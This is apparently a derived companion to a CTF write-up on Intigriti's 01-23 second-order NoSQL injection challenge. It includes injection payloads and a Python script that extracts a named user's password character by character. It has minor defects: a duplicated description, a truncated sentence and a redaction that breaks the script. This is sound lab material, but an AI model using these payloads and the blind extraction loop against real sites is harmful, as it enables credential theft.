# 01 23 second order nosqli

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-FD10FC19A86E9A1E`
> Repository: Crypto-Cat/CTF
> Original path: web/Intigriti_Monthly/01-23_second_order_nosqli/writeup.md
> Source: https://github.com/Crypto-Cat/CTF/blob/5fcc2f5404842fee83b43fa2dae783722e75167f/web/Intigriti_Monthly/01-23_second_order_nosqli/writeup.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** CTF
**Difficulty:** 

## Description

Hey there! I'm JacquesPhil and I bet I have more friends than you do! That's why I wrote this tool to prove it! Just input my name and be baffled by the amount of friends I have! I bet your name isn't even in here! That's because me and my friends are just way more noteworthy than you! One of my friends even works for Intigriti, and his password is the flag. But I'm not even worried. Somebody with less friends than me would never be able to hack this website! I also rollback the database every 15 minutes, that way I always have the most friends!

## Concept

Hey there! I'm JacquesPhil and I bet I have more friends than you do! That's why I wrote this tool to prove it! Just input my name and be baffled by the amount of friends I have! I bet your name isn't even in here! That's because me and my friends are just way more noteworthy than you! One of my friends even works for Intigriti, and his password is the flag. But I'm not even worried. Somebody with less friends than me would never be able to hack this website! I also rollback the database every 15 minutes, that way I always have the most friends!

## Objective

Reproduce the documented solution for 01 23 second order nosqli and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Solution
- Solve Script

## Tools

sqlmap, python

## Phases

### exploitation: Solution

Set username and password to XSS payload and get a callback to ngrok! No viable path, since no user will know to search for that string, let alone the target account (victim/admin/bot) 😆 Created user called test and then changed the email to a%40a.com" and get a 500 error when searching for test. Change it back to a%40a.com and the search function works again. Let's try a NoSQL injection payload " || "1"=="1 which evaluates to true. Search for test and it returns a user, probably the one we are

Documented artifact:

**Expected:** a%40a.com"+||+"1"%3d%3d"1
...
{"username": "FrankSnys", "friends": 50}
...
a%40a.com"+||+"1"%3d%3d"2

### exploitation: Solve Script

Here's one to dump the flag from the target user 😎 Could improve on the script using a binary search, e.g. Blind SQLi binary search but I cba 😸 Here's an awesome solution using a ternary search to achieve the same goal with 185 requests, instead of ~600 🔥

```python
import requests
import string

url = 'https://challenge-0123.intigriti.io/'
username = 'cat'
password = <REDACTED_SECRET>'
flag = 'INTIGRITI{'

# Create a session
session = requests.Session()

# Register user
response = session.post(url + 'login.html', data={'username': username, 'password': password})

while True:
    new_char = False
    for char in string.printable:

        # Update email (including our NoSQL payload)
        response = session.post(
            url + 'editor.html',
            data={
                'email': 'crypt@cat.hax"||this.username=="PinkDraconian"&&this.password[' + str(len(flag)) + ']=="' + char})

        # Perform search
        response = session.get(url + '/api/friends?q=' + username)

        # 'null' means char incorrect
        if response.status_code == 200 and response.text != 'null':
            new_char = True
            flag += char
            print('char: ' + char)
            break

    # End of the loop and no new char? Must have the flag!
    if not new_char or (new_char and char == '}'):
        break

# Print the flag :)
print('flag: ' + flag)
```

## Source

- Repository: `Crypto-Cat/CTF`
- Path: `web/Intigriti_Monthly/01-23_second_order_nosqli/writeup.md`
- Commit: `5fcc2f5404842fee83b43fa2dae783722e75167f`
- URL: https://github.com/Crypto-Cat/CTF/blob/5fcc2f5404842fee83b43fa2dae783722e75167f/web/Intigriti_Monthly/01-23_second_order_nosqli/writeup.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
